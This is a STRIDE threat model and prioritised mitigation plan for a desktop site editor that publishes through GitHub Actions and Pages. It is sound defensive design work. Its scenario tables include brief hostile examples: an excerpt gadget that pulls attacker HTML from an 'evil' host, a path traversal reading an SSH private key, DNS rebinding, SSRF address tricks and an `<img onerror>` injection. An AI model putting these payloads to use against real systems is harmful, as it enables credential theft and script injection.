# 04 · STRIDE threat model and mitigation plan

Status: design draft for review, 2026-12-11. This document assesses `01-system-architecture.md` ("01 §x"), reconciled with `02-edit-render-publish-and-github.md` ("02 §x"). Controls that 02 already specifies count as **existing**; §4 adds only what is missing. **PROPOSAL** marks my own ideas, and **CONFLICT** marks a tension with a requirement or decision.

**Scope:** the local desktop editor (E6), the GitHub publish chain, the published site and its readers, and the capture extension (EX5, later). The hosted editor is out of scope (SEC4); §5.3 lists where its risks differ. Modules in iteration 1 are written by the author, so their threat is bugs (SEC5). Malicious third-party modules (SEC1, SEC3) are rated as a future scenario.

## 0. Method

**Rating: risk = likelihood (1–3) × impact (1–3). High = 6–9, Medium = 3–4, Low = 1–2.** Ratings are residual: they assume that what REQUIREMENTS, DEC-1…13, 01 and 02 already specify is built as written. A bracketed rating, e.g. `L [H]`, is the rating once malicious third-party modules exist.

| Score | Likelihood | Impact |
|---|---|---|
| 3 | normal use, any web page, or any excerpted site | credentials or repo lost; script on the published site; private data made public; code execution on the author's machine |
| 2 | a plausible bug or a common attacker capability | one page defaced; drafts read locally; checks bypassed; recoverable loss |
| 1 | a rare condition or a targeted attacker | nuisance; self-DoS |

**Assets:** A1 GitHub credentials · A2 editor session (boot token, `sid`, CSRF token, preview capability) · A3 unpublished content and personal data · A4 published site and domain · A5 repo integrity (`main`, workflows, rulesets) · A6 the author's machine · A7 readers · A8 module store and lock · A9 availability.

## 1. Decomposition, data flow and trust boundaries

```mermaid
flowchart LR
  subgraph DESK["Author desktop (E6)"]
    subgraph BR["Browser profile"]
      UI["Host UI (Vue)"]
      ME["Module editors (same realm)"]
      W["Preview worker: render-core.wasm"]
      WM["Module wasm (jco glue)"]
      F["Preview frame (opaque origin)"]
      EXT["Capture extension (EX5)"]
    end
    SVC["Editor service: api, engine, publish, github, excerpts"]
    MH["Module wasm (wasmtime)"]
    KC[("OS keychain")]
    FS[("Workspace, drafts, modules, cache")]
    LP["Other local processes / OS users"]
  end
  GH[("GitHub API + git")]
  ACT["Actions: site-checks, site-deploy"]
  PG["Pages + custom domain"]
  RD["Readers: page runtime, KaTeX, search, tx-refresh"]
  EXS["External sites"]
  DIST["Installer / updates"]
  SC["Supply chain: crates, npm, actions, KaTeX, modules"]
  LAN["LAN"]
  ME -- "TB2" --- UI
  UI -- "TB1 REST + SSE" --- SVC
  UI -- "TB3 postMessage" --- W
  W -- "TB4" --- WM
  UI -- "TB3 HTML" --> F
  F -- "TB3 GET /p/cap" --> SVC
  SVC -- "TB4" --- MH
  SVC -- "TB5" --- KC
  SVC -- "TB5" --- FS
  SVC -- "TB6" --> GH
  GH -- "TB7" --> ACT
  ACT -- "TB7 artifact" --> PG
  PG -- "TB8" --> RD
  SVC -- "TB9 fetch" --> EXS
  EXT -- "TB10 /captures" --> SVC
  EXS -. "TB10 DOM" .-> EXT
  DIST -- "TB11" --> SVC
  SC -. "TB12" .-> SVC
  SC -. "TB12" .-> ACT
  LP -. "TB13" .-> SVC
  LAN -. "TB14 refused" .-> SVC
```

| TB | Boundary | Control in the design today |
|---|---|---|
| 1 | Host UI ↔ service | Loopback bind, Host allowlist, Strict cookie, Origin + CSRF header, `Sec-Fetch-Site`, CSP (01 §6.4) |
| 2 | Module editors ↔ host UI | None: same realm; frame shim later (01 §4.3) |
| 3 | Preview frame and worker ↔ editor | Opaque-origin frame; capability route (01 §6.4, §7.4) |
| 4 | Module wasm ↔ host | No WASI; import list; epoch deadline, `StoreLimits`, caps; sanitizer; watchdog |
| 5 | Editor ↔ keychain and filesystem | Keychain; in-memory access token; validated keys |
| 6 | Editor ↔ GitHub | App user tokens, one repo, 8 h, PKCE + `state` (DEC-2, 02 §2.4) |
| 7 | Actions ↔ repo | Least privilege, SHA pins, ruleset, environment, drift detection (02 §4) |
| 8 | Pages ↔ readers | Sanitizer; A5 rules; TR5 hash; CI lint (02 §3.3) |
| 9 | Editor ↔ external sites | Sanitizing (EX4) |
| 10 | Extension ↔ editor and pages | Pairing token + Origin |
| 11 | Installer and updates | Signing, attestations, notice (02 §5.3–5.4) |
| 12 | Supply chain | Locked builds, audits (02 §5.1); module lock |
| 13 | Local processes and OS users | Session secret; socket ACL |
| 14 | LAN | Loopback bind |

Local Network Access (LNA) is not a control here. Chrome prompts on requests into a more private address space; Firefox 153 enables it by default; WebKit's implementation is still open (bug 250607, status NEW). It covers neither navigations (unverified; Chrome's guide doesn't address them, confirm in spike), loopback-to-loopback requests, extensions nor non-browser clients.

## 2. STRIDE by boundary and element

Columns: L = likelihood, I = impact, R = risk. The last column names the gap and points to its action in §4.

### TB1 · Host UI ↔ editor service (`api`)

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T1.1 | S, E | DNS rebinding: `evil.example` re-resolves to 127.0.0.1, then calls the API "same-origin" | A2, A3 | 1 | 3 | M | Host allowlist; Strict cookie | Exact `host:port` match on every route, including `/p/` and `/oauth/callback`; tests → M1 |
| T1.2 | T, E | CSRF: a cross-site form POST or `no-cors` fetch hits `/publish` or `/modules/install`. LNA doesn't gate navigations | A4, A5 | 1 | 3 | M | Origin + CSRF header | Reject non-JSON bodies; tests → M1 |
| T1.3 | E | XSS in the host UI through module diagnostics, titles or excerpt previews rendered as HTML. `script-src 'self'` also admits same-origin uploads under `/p/` | A1–A5 | 1 | 3 | M | Vue escaping; CSP | No `v-html` ban; CSP paths too wide → M3 |
| T1.4 | I | Cookies aren't port-isolated (RFC 6265): a hostile service on another 127.0.0.1 port receives `sid` and replays it on cookie-only GETs and SSE to read drafts | A3 | 1 | 2 | L | Mutations need the CSRF header | **PROPOSAL:** a header secret on GETs; an SSE ticket (cheap) |
| T1.5 | R | No record of who started a publish, install, setup change or capture | A5 | 2 | 1 | L | Publish journal (02 §2.5) | Append-only audit log (cheap) |
| T1.6 | S | Framing the UI; replaying the boot token | A2 | 1 | 1 | L | Strict cookie; one-time 60 s token | `frame-ancestors 'none'` (M1) |
| T1.7 | I | Port-scan fingerprinting of the author | A7 | 2 | 1 | L | LNA (partial) | Accept |

### TB2 · Module editors ↔ host UI (same realm)

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T2.1 | E | Editor JS can read the CSRF token and call any endpoint (publish, install, setup). Today the risk is bugs; later, malice | A1–A5 | 1 | 2 | L [H] | Frame shim planned | → M5, M11 (before third parties) |
| T2.2 | T | A buggy editor mutates shared reactive host state or saves into another entry | A3 | 2 | 2 | M | `If-Match`; git history | Instance-scoped `services`; cloned values → M5 |
| T2.3 | D | An editor's loop freezes the UI | A9 | 2 | 1 | L | Autosave | Frame shim later |
| T2.4 | T | A custom-element tag collision hijacks another module's editor or `ek-*` widgets | A3 | 1 | 2 | L [M] | none | Module-prefixed tags (M5) |

### TB3 · Preview worker and frame ↔ editor

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T3.1 | I | The frame navigates away (the author clicks an external link in the preview, or a library sets `location`). Because the frame's origin is opaque the host posts to `"*"`, so later draft HTML reaches the new site | A3 | 2 | 2 | M | `event.source` check (inbound only) | MessageChannel; re-create the frame → M4 |
| T3.2 | E | A `/p/` resource opened **top-level** ("Open image in new tab" on a scripted SVG, or `frame.html`) runs at the editor's origin, because the opaque origin comes only from the iframe attribute. It can call the API with the cookie | A1–A5 | 2 | 3 | **H** | none | `CSP: sandbox` header and `nosniff`; no GET returns the CSRF token → M4, M3 |
| T3.3 | I | The capability leaks (frame scripts read `document.URL`; Referer); with `ACAO: *` the reader can fetch draft media | A3 | 1 | 2 | L | 256-bit, per session | `no-referrer`; egress CSP (M4) |
| T3.4 | I | Remote resources in the preview track the author or carry exfiltrated data | A3 | 2 | 1 | L | none | Frame CSP (M4) |
| T3.5 | T | Forged `focus-field` or other frame messages | A3 | 1 | 1 | L | `event.source` | Schema checks (M4) |
| T3.6 | D | Runaway or OOM render in the worker | A9 | 2 | 1 | L | Watchdog | Respawn backoff |

### TB4 · Module wasm ↔ host (wasmtime; jco in the worker)

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T4.1 | E | Wasmtime sandbox escape: Critical escapes in April and October 2026, several on aarch64 (Apple silicon) | A1, A6 | 1 | 3 | M [H] | No WASI; few imports | Patch cadence → M14 |
| T4.2 | E, I | Path traversal in imports: `assets.resolve("../../.ssh/id_ed25519")`, `module:../`, absolute paths or symlinks copy private files into `site/`, which is a public repo | A3, A6 | 1 | 3 | M [H] | Entry dir + module chain; publish blocks symlinks (02 §2.6) | Read-time normalization and symlink policy → M8 |
| T4.3 | E, T | Aux-file abuse: a name like `../../.github/workflows/x.yml`, or `.svg`, `.xhtml` or `.js` aux files serving script on the site | A4, A5 | 1 | 3 | M [H] | `.html` aux rejected; `.github/**` taken from the base commit (02 §2.3); CI file-type lint (02 §3.3) | Validate names in `module-host` → M8 |
| T4.4 | T | Sanitizer bypass: mXSS through SVG/MathML namespace confusion (ammonia RUSTSEC-2025-0071) or parser differentials | A4, A7 | 1 | 3 | M [H] | Allowlist; final pass; nightly fuzz; CI lint (02 §3.3, §5.1) | Profiles; reparse differential → M6 |
| T4.5 | E | **Script gadgets:** `data-*` and class pass the sanitizer, and the runtime acts on them. An excerpt carrying `<div class="tx" data-tx-src="https://evil/…">` makes `tx-refresh.js` inject attacker HTML; `data-check-exempt` may silence checks. Excerpts are hostile today (EX4) | A4, A7 | 2 | 2 | M | CI aborts other-origin requests, which fails check 12 (02 §4.2) | Reserved attributes; same-origin runtime → M6, M7 |
| T4.6 | D | Epoch interruption fires only in wasm, so slow host imports run to completion: quadratic Markdown (cf. comrak CVE-2023-28626; unverified), many crossing annotations. Host allocations fall outside `StoreLimits` | A9 | 2 | 2 | M | Input caps; nightly fuzz (02 §5.1) | Host budgets → M9 |
| T4.7 | I | Publish builds show `draft = true` entries to modules, so aggregator lists, `index.json` and `feed.xml` publish them | A3 | 2 | 2 | M | none | Exclude drafts at the host → M12 |
| T4.8 | S | A package claims `core.blog` or a parent's id, or swaps a locked version | A8 | 1 | 2 | L [M] | sha256 at install | Reserve `core.*`; hash at every load (M11) |
| T4.9 | T | A tampered `.cwasm` cache file (deserializing it is unsafe) | A6 | 1 | 1 | L | Own cache only | Needs same-user write already; High if hosted |
| T4.10 | T | `org-write` used out of scope | A3 | 1 | 2 | L | Re-validated | Accept |

### TB5 · Editor ↔ OS keychain and filesystem

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T5.1 | I | Tokens leak through logs, panic messages, crash dumps, argv, UI toasts or SSE | A1 | 2 | 3 | **H** | Push uses a git2 credential callback (02 §2.3); research C.3 | Redaction, non-dumpable process, canary test → M2 |
| T5.2 | I | The manifest-flow PEM or webhook secret is kept: a non-expiring way to mint installation tokens | A1 | 1 | 3 | M | Zeroized and discarded (02 J1) | Make it structural; test → M2 |
| T5.3 | I, T | Workspace escape through API paths (`..`, `C:`, UNC, `CON`, `:stream`, case collisions) or symlinks and junctions in a cloned repo (02 J8 "connect existing site"); whatever is read can be published | A3, A6 | 1 | 3 | M | Validated keys; path rules (02 J3) | → M8 |
| T5.4 | I, E | Same-user malware reads the unlocked Secret Service (no per-app ACL), the cookie store or process memory | A1–A6 | 1 | 3 | M | One repo; 8 h tokens | Accepted residual; → M2, M13 |
| T5.5 | I | Data directories readable by other OS users (umask) | A3 | 1 | 2 | L | none | 0700 (cheap) |
| T5.6 | D | Caches, drafts or uploads fill the disk | A9 | 1 | 1 | L | Snapshot ring, trash TTL (02 §2.1) | Accept |

### TB6 · Editor ↔ GitHub API and git

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T6.1 | E | A stolen token holds Administration, Workflows, Pages and Repository creation write: it can delete the repo, drop rulesets or backdoor workflows | A4, A5 | 1 | 3 | M | One repo; 8 h; drop Administration after setup (02 J7, proposal) | Step down every setup-only permission → M13 |
| T6.2 | S | Code injection or interception at the manifest-flow redirect (which returns the PEM and secrets), or login CSRF at the OAuth callback binding an attacker's repo | A1, A4 | 1 | 3 | M | `state` on both flows (02 J1); PKCE | One-shot listeners; tests → M2 |
| T6.3 | T | Auto-merge on the wrong head (a stranger's fork PR, or a concurrent push) | A4 | 1 | 3 | M | `head=<owner>:<branch>`, `expectedHeadOid`, `sha` guard (02 §2.4–2.5) | Test that `expectedHeadOid` is sent and honored (it exists on `EnablePullRequestAutoMergeInput` and `MergePullRequestInput` on github.com) → M10 |
| T6.4 | I | **Drafts and failed saves go public.** Commits take `_source/**` from the workspace (02 §2.3), so `draft = true` entries are pushed. Failed saves sit in open PRs (DEC-13), and after Discard they stay reachable through PR refs until GitHub Support purges them | A3 | 3 | 2 | **H** | none | → M12 |
| T6.5 | I | Photo GPS and device serials published (R7 publishes files as provided); copies of paywalled excerpts | A3 | 3 | 2 | **H** | Noreply author (02 §2.3) | → M12 |
| T6.6 | I | Third-party secrets pasted into content are pushed | A3 | 1 | 2 | L | Blocking pre-push scan; push protection (02 §2.6, J1) | — |
| T6.7 | R | Commits from a stolen token are indistinguishable from the editor's | A5 | 1 | 1 | L | Commit trailers | Audit log |
| T6.8 | D | A GitHub outage or rate limit | A9 | 1 | 1 | L | Draft store; idempotent resume (02 §2.5) | Accept |

### TB7 · GitHub Actions ↔ repo

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T7.1 | E | A compromised action in `package` or `deploy` (`id-token`, `pages: write`) deploys anything. tj-actions moved tags in more than 23,000 repos (2025); an industry report (not GitHub) describes 2026 impostor-commit incidents; a SHA pin guarantees immutability, not provenance | A4 | 1 | 3 | M | SHA pins, `sha_pinning_required`, GitHub-owned actions only (02 §4.8) | Workflow lockfile → M15 |
| T7.2 | E | Harness supply chain (npm, Playwright, browsers) forges a pass | A4 | 1 | 2 | L | `npm ci --ignore-scripts`; read-only token; no secrets (02 §4.2) | Digest-pinned image (M15) |
| T7.3 | E | Fork-PR pwn requests, self-hosted runners, `${{ }}` injection | A5 | 1 | 1 | L | No `pull_request_target`/`workflow_run`, env-only interpolation, external-contributor approval, zizmor (02 §4.8) | — |
| T7.4 | T | Unchecked deploy: bootstrap commit A, or a ruleset edited away | A4 | 1 | 2 | L | No bypass actors; `main`-only environment; `verify.mjs` (02 §4.6–4.7) | Residual path is T6.1 |
| T7.5 | T | Workflow drift or a backdoor goes unnoticed | A5 | 1 | 2 | L | `templates.json` drift detection before each Save (02 §4.9) | — |
| T7.6 | S | A same-named status from another source | A4 | 1 | 1 | L | `integration_id` pin (02 §4.7) | — |
| T7.7 | I | Public check screenshots of unpublished pages | A3 | 2 | 1 | L | 14-day retention | Already public (T6.4) |
| T7.8 | T | Module check probes (`.site/checks/`, 02 §4.4) share the page context with the baseline probes, so they can patch measurements, including the non-waivable checks | A4 | 1 | 2 | L [M] | Trusted like their module (SEC5) | Separate contexts (M11) |

### TB8 · Pages ↔ readers (page runtime, KaTeX, search, transclusion)

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T8.1 | E | DOM XSS in the runtime: `list-search.js` renders `index.json` titles, `cite-popup.js` copies HTML, `tx-refresh.js` uses `innerHTML` | A4, A7 | 2 | 2 | M | Build sanitizing; CI catches noisy payloads | → M7 |
| T8.2 | T | No defense in depth: Pages sends no custom headers, and a meta CSP can't carry `frame-ancestors`, `sandbox` or reporting | A4, A7 | 2 | 2 | M | CI static lint (02 §3.3) | Meta CSP → M7 |
| T8.3 | E | A scripted SVG (uploaded, or copied from an excerpt) opened directly runs on the author's domain | A4 | 2 | 2 | M | none | → M6 |
| T8.4 | T, D | KaTeX: a compromised release on upgrade; macro DoS from excerpted math (CVE-2024-28243/-28244, fixed in 0.16.10); `trust: true` | A4, A7 | 1 | 3 | M | Pinned and self-hosted (DEC-7, 02 §3.1) | → M16 |
| T8.5 | S | Domain takeover if verification is skipped (setup step optional) and Pages is later disabled; wildcard DNS | A4 | 1 | 3 | M | TXT shown, HTTPS enforced (02 J1) | → M17 |
| T8.6 | I | Hotlinked media track readers | A7 | 2 | 1 | L | No external subresources (02 §3.3) | — |
| T8.7 | T | DOM clobbering through excerpt `id`/`name` | A4 | 2 | 1 | L | Duplicate IDs rejected | M6 |
| T8.8 | D | Heavy pages; fragment fetch storms | A7 | 1 | 1 | L | DEC-12 jank check | Accept |

### TB9 · Editor ↔ external sites (`excerpts`)

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T9.1 | I, E | SSRF: excerpt URLs (pasted, captured, or stored and re-fetched on save, EX3) reach a router, the editor's own port or other local services; the response is stored as an excerpt and pushed publicly | A3, A6 | 1 | 3 | M | none | → M18 |
| T9.2 | D | Gzip bombs, endless bodies, huge DOMs | A9 | 2 | 1 | L | 10 s budget (02 J5) | Caps (M18) |
| T9.3 | I | Re-checks reveal the author's IP and activity to cited sites | A3 | 2 | 1 | L | Only entries in the save (02 J5) | Accept |
| T9.4 | S | Cloaking or forged citation metadata | A4 | 2 | 1 | L | Author review | Accept |

### TB10 · Capture extension (EX5, later)

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T10.1 | E | A hijacked store account ships a malicious update (as with Cyberhaven, Dec 2024, which stole sessions); broad host permissions let it read the editor DOM (CSRF token) and github.com sessions | A1–A3 | 1 | 3 | M | none | → M19 |
| T10.2 | S | Impersonating the extension at `/captures`; a loose Origin exception (`null`, `chrome-extension://*`) | A3 | 1 | 2 | L | Pairing + Origin | M19 |
| T10.3 | I | Page scripts reach the pairing token (content script, `externally_connectable`) | A2 | 1 | 2 | L | none | M19 |
| T10.4 | T | Page JS falsifies the selection or metadata | A4 | 2 | 1 | L | Sanitizer | Inbox review (M19) |

### TB11 · Installer and update channel

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T11.1 | T, E | Hijacked distribution: release CI or signing compromised, a fake page or tap, a tampered `curl \| sh`; Linux has only checksums and attestations that few users verify | A1, A6 | 1 | 3 | M | Immutable releases, attestations, OIDC signing, release environment (02 §5.3) | → M20 |
| T11.2 | E | Known wasmtime, sanitizer and KaTeX flaws persist because the update notice is opt-in (02 §5.4) | A4, A6 | 2 | 2 | M | Daily notice if allowed | → M20, M14 |
| T11.3 | E | DLL search order, writable install directory, PATH | A6 | 1 | 2 | L | Signed | Per-user install |

### TB12 · Supply chain: module packages and dependencies

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T12.1 | E | A typosquatted crate (faster_log and async_println, 2025) in a binary that holds tokens; `build.rs` and proc-macros run at build time | A1, A6 | 1 | 3 | M | cargo-deny/audit, `--locked` (02 §5.1) | cargo-vet for new crates → M21 |
| T12.2 | E | A compromised npm package in the UI, Tiptap, Vite or page-runtime toolchain (Shai-Hulud, 2025) puts malicious JS in the UI realm or on every page. Audits only catch known advisories | A1–A7 | 2 | 3 | **H** | Frozen lockfile, `pnpm audit`, Dependabot cooldown | → M21 |
| T12.3 | E | Module editor JS and libraries (M1b) are **unsandboxed JS**: the wasm sandbox covers renderers only. `.sitemod` files are unsigned | A1–A7 | 1 | 3 | M [H] | Import approval; sha256; plan in 02 §5.6 | → M11 (before third parties) |
| T12.4 | T | A changed `modules.lock` prompts installing an unexpected module | A8 | 1 | 2 | L | Install prompt | Show hash and source (M11) |

### TB13 · Other local processes and OS users

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T13.1 | E | Another OS user asks the instance socket or pipe for a **fresh boot token**. Windows' default pipe DACL grants read to Everyone and anonymous; pipes accept SMB clients | A1–A5 | 1 | 3 | M | Research A.3 | → M1 |
| T13.2 | S | Squatting the socket path in a shared temp directory | A2 | 1 | 2 | L | none | Owner check (M1) |

### TB14 · LAN

| ID | STRIDE | Scenario | Assets | L | I | R | Existing | Gap → action |
|---|---|---|---|---|---|---|---|---|
| T14.1 | E | A non-loopback bind (misconfiguration, the E6 advanced mode) exposes the API over cleartext | A1–A5 | 1 | 3 | M | "Refuse other binds" | Enforce in code → M1 |
| T14.2 | T | `http://` excerpt sources tampered in transit | A4 | 1 | 1 | L | Sanitizer | HTTPS upgrade (M18) |

## 3. Risk summary

| Rating | Count | IDs |
|---|---|---|
| **High** | 5 | T3.2, T5.1, T6.4, T6.5, T12.2 |
| **Medium** | 32 | T1.1–1.3, T2.2, T3.1, T4.1–4.7, T5.2–5.4, T6.1–6.3, T7.1, T8.1–8.5, T9.1, T10.1, T11.1, T11.2, T12.1, T12.3, T13.1, T14.1 |
| **Low** | 39 | the rest |

Doc 02's GitHub controls lowered T6.6, T7.1–T7.5 and T9.3. With malicious third-party modules, T2.1, T4.1–4.4 and T12.3 become High, and T2.4, T4.8 and T7.8 become Medium.

**Top 10** (by score, then impact):

1. T6.4: drafts and failed saves are pushed to the public repo and survive Discard.
2. T6.5: photo GPS and device serials are published.
3. T3.2: a top-level `/p/` SVG or `frame.html` runs at the editor's origin.
4. T12.2: a compromised npm package in the UI or page runtime.
5. T5.1: tokens leak through logs, dumps or the UI.
6. T4.5: excerpt markup drives runtime scripts (`tx-refresh.js`, `data-check-exempt`).
7. T3.1: draft HTML is posted to a navigated preview frame.
8. T4.7: drafts reach aggregator lists and feeds.
9. T8.1: DOM XSS in `list-search.js`, `cite-popup.js` or `tx-refresh.js`.
10. T4.6: host-side DoS that bypasses the epoch deadline.

**Impact-3 watch list:** T4.2/T5.3 (private files published), T6.1 (setup permissions), T4.4 (sanitizer bypass) and T7.1 (impostor action commits).

## 4. Prioritized mitigation actions (all High and Medium risks)

"When": **It1** = iteration 1; **Pre-3P** = before any third-party module; **Later** = with EX5 or auto-update.

| # | Addresses | Action | Where | Trace | When | Verification |
|---|---|---|---|---|---|---|
| **M12** | T6.4, T6.5, T4.7 | **Confidentiality gate** (adds to 02 §2.3/§2.6). (a) `draft = true` entries stay local: kept out of the composed tree and the Publish-profile SiteIndex. (b) A pre-push **warning** on GPS EXIF/XMP and serials, with a lossless strip. (c) The Save dialog says: "public on GitHub now, even if checks fail; Discard can't erase it" | `engine`, `publish` | R3, R7, DEC-13, A2 | It1 | Draft fixture missing from the tree, `index.json` and `feed.xml`; a GPS JPEG raises the warning |
| **M4** | T3.1, T3.2 | **Preview containment.** Every `/p/` response sends `CSP: sandbox`, `nosniff` and `no-referrer`. `frame.html` adds `allow-scripts` and `default-src 'none'`, with sources limited to the capability prefix, `blob:` and `data:`. Host and frame talk over a `MessageChannel` set up by nonce handshake, never `"*"`. A second `load` re-creates the frame; links open in a `noopener` tab | `api` `/p/`, `ui/preview-worker` | E5, DEC-10, 01 §7.4 | It1 | Playwright: a top-level SVG runs with origin `"null"` and its API calls fail; after a link click, no message is delivered |
| **M2** | T5.1, T5.2, T6.2 | **Credential hygiene.** `secrecy`/`zeroize` types with no `Serialize` or `Display`; a tracing redaction layer; a panic hook that scrubs secrets; `PR_SET_DUMPABLE=0`, no core dumps; the PEM type can't be persisted; one-shot callback listeners | `github`, `api` | DEC-2, DEC-3, R1 | It1 | Canary-token end-to-end run, then grep logs, `state/`, `.git/config`, dumps, argv and SSE |
| **M21** | T12.1, T12.2 | **Dependency hygiene** (adds to 02 §5.1). pnpm: dependency build scripts allowlisted (`allowBuilds`, with `strictDepBuilds`), `minimumReleaseAge` ≥ 1 day, `blockExoticSubdeps`, `trustPolicy: no-downgrade`. cargo-vet for new crates. UI builds in CI only; developers install inside a container | `ui/`, workspace | G5, SEC3 | It1 | An unapproved build script fails the install; CI fails on an unvetted crate |
| **M6** | T4.4, T4.5, T8.3 | **Sanitizer profiles.** `module`: manifest custom elements allowed. `excerpt`: no custom elements, `svg`, `math`, forms, `id`/`name` or `data-*`; media only from copies; http(s) and mailto links only. **Reserved runtime vocabulary** (`data-tx-*`, `data-ann*`, `data-requires-js`, `data-check-exempt`, `data-field`, classes `tx`, `ann-*`, `math`) is stripped from all non-template input; the harness reads exemptions only from the plan. Uploaded SVG is sanitized; captured SVG is refused | `render-core`, harness | SEC5, EX4, A5, P5e | It1 | Gadget corpus; idempotence; a DOMParser reparse differential in three engines |
| **M7** | T8.1, T8.2, T4.5 | **Runtime and site CSP.** The runtime writes DOM via `textContent`; `tx-refresh.js` fetches only same-origin `/…` paths; `cite-popup.js` clones endnote nodes. Every page carries a meta CSP: `default-src 'self'; script-src 'self'; style-src-elem 'self' 'sha256-…'; style-src-attr 'unsafe-inline'` (KaTeX); `img-src 'self' data:; object-src 'none'; base-uri 'none'; form-action 'none'`. **PROPOSAL:** add `require-trusted-types-for 'script'`, after checking that the meta form works in all three engines | `page-runtime`, `render-core` | DEC-7, TR3, TR5, A3, B5 | It1 | A CSP violation fails check 12; tests with a hostile `index.json` and `fragments.json` |
| **M9** | T4.6 | **Host budgets.** A `Budget` threaded through render-core: a deadline checked in parser, segmenter and citation loops (`E-BUDGET`), depth and annotation caps, a per-call count of bytes returned to the guest, and a per-build time limit | `render-core`, `module-host` | SEC5 | It1 (API now) | The quadratic corpus finishes in under 1 s or returns `E-BUDGET` |
| **M8** | T4.2, T4.3, T5.3 | **Path confinement at read time.** A `SafePath` type: NFC, relative, no `..`, drives, UNC paths, ADS or reserved names, with case-fold checks. LocalFs refuses symlinks and junctions (`O_NOFOLLOW`). Assets resolve only within the entry directory and the module chain. Aux files: one segment; `.xml`, `.json` or `.txt` only | `store`, `module-host` | R4, R6, M2, E4 | It1 | Traversal corpus, Windows included; a symlinked clone fixture |
| **M13** | T6.1, T5.4 | **Permission step-down** (extends 02 J7.4). After setup, remove Administration, **Workflows, Pages and Repository creation** (removal is immediate and needs no approval); re-grant them through J7 for template or settings upgrades | setup, `doctor` | DEC-2, DEC-3, R5 | It1 | `doctor` flags elevated permissions; publish end-to-end test with the reduced set |
| **M15** | T7.1 (T7.2, T7.8) | **Actions deltas to 02 §4.** Adopt a **workflow lockfile** (`.github/workflows/actions.lock`, GA 2026-10-28) plus the "Require lockfile" policy, because SHA pins give immutability but not provenance (an industry report describes impostor-commit incidents), and `sha_pinning_required` only checks that the ref is a 40-character SHA. GitHub's lockfile adds provenance, though GitHub notes that locking does not determine whether a dependency is safe. Prefer the digest-pinned Playwright image to `actions/cache`. `site-deploy` refuses commits that aren't PR merges with a green `site-checks` | templates | P3, R5, DEC-11 | It1 | zizmor and actionlint clean; a lockfile-stale check in CI |
| **M10** | T6.3 | **Auto-merge head guard.** `enablePullRequestAutoMerge` takes `expectedHeadOid` on github.com; always send it, and test that a mismatched head is refused | `github` | P3, DEC-13 | It1 | Mock GitHub: a concurrent push and a same-named fork PR |
| **M1** | T1.1, T1.2, T13.1, T14.1 | **Ingress hardening.** Exact `host:port` on all routes; mutations need exact Origin, the CSRF header and a JSON body; `frame-ancestors 'none'`. A non-loopback bind is a hard error. The socket sits in a per-user 0700 directory with a peer-UID check; the Windows pipe gets an explicit DACL and `PIPE_REJECT_REMOTE_CLIENTS` | `api`, `site-editor` | E6, research A.1–A.3 | It1 | Matrix test: rebinding `Host`, form POST, `Origin: null`, `text/plain`, a second OS user (Linux and Windows CI) |
| **M3** | T1.3 | **Host UI XSS.** `vue/no-v-html` set to error; module strings rendered as text; excerpt previews only in the frame. UI `script-src` limited to `/ui/` and `/modules/`, plus `object-src 'none'` and `base-uri 'none'`; Trusted Types in report-only mode. No GET returns the CSRF token | `ui/host`, `api` | 01 §6.4, DEC-5 | It1 | Lint; Playwright injection of `<img onerror>` |
| **M14** | T4.1, T11.2 | **Wasmtime posture.** Cranelift only (no Winch); a supported LTS line; a daily RustSec gate; a release within 7 days of an advisory; no unused proposals | `module-host`, releases | DEC-1, SEC1 | It1 | CI gate; a `Config` assertion test |
| **M16** | T8.4 | **KaTeX.** ≥ 0.16.10 with vendored checksums; `trust: false`, `maxExpand: 1000`, `maxSize`, `strict`; upgrades by reviewed diff | `xtask`, `page-runtime` | DEC-7, EX1 | It1 | The advisory macro corpus renders within budget |
| **M18** | T9.1 | **Safe fetcher.** http(s) only; connect to the pinned resolved IP; refuse private, loopback, link-local, CGNAT and metadata ranges (including IPv4-mapped) on every redirect (at most 5); no cookies; size and DOM caps | `excerpts` | EX2, EX3, EX5 | It1 | SSRF suite (rebinding DNS, `0x7f000001`, `[::ffff:127.0.0.1]`); bomb fixtures |
| **M17** | T8.5 | **Domain.** Require verification before `PUT /pages {cname}`; warn on wildcard DNS; remove DNS records before disabling Pages | setup, `doctor` | G2, DEC-11 | It1 | `doctor` checks DNS and verification |
| **M20** | T11.1, T11.2 | **Updates.** Make the security-release check on by default: one unauthenticated GET, no telemetry. Signed deb and rpm repositories in v1; auto-update later verifies the attestation (02 §5.4) | `site-editor`, release CI | E6 | It1; Later | Banner test; `gh attestation verify` smoke test |
| **M5** | T2.2 (T2.1, T2.4) | **Editor containment.** Now: the CSRF token sits in a closure; `services` is instance-scoped and passes cloned values; the server checks the module on `PUT`; tags carry a module prefix; `editor-api` messages are postMessage-serializable. Pre-3P: the `isolation = "frame"` shim is mandatory for non-built-ins, with server-side checks of each module's scope | `editor-kit`, `ui/host`, `api` | M1a, DEC-4, SEC1 | It1; Pre-3P | A test module calling `/api/v1/publish` fails; shim conformance suite |
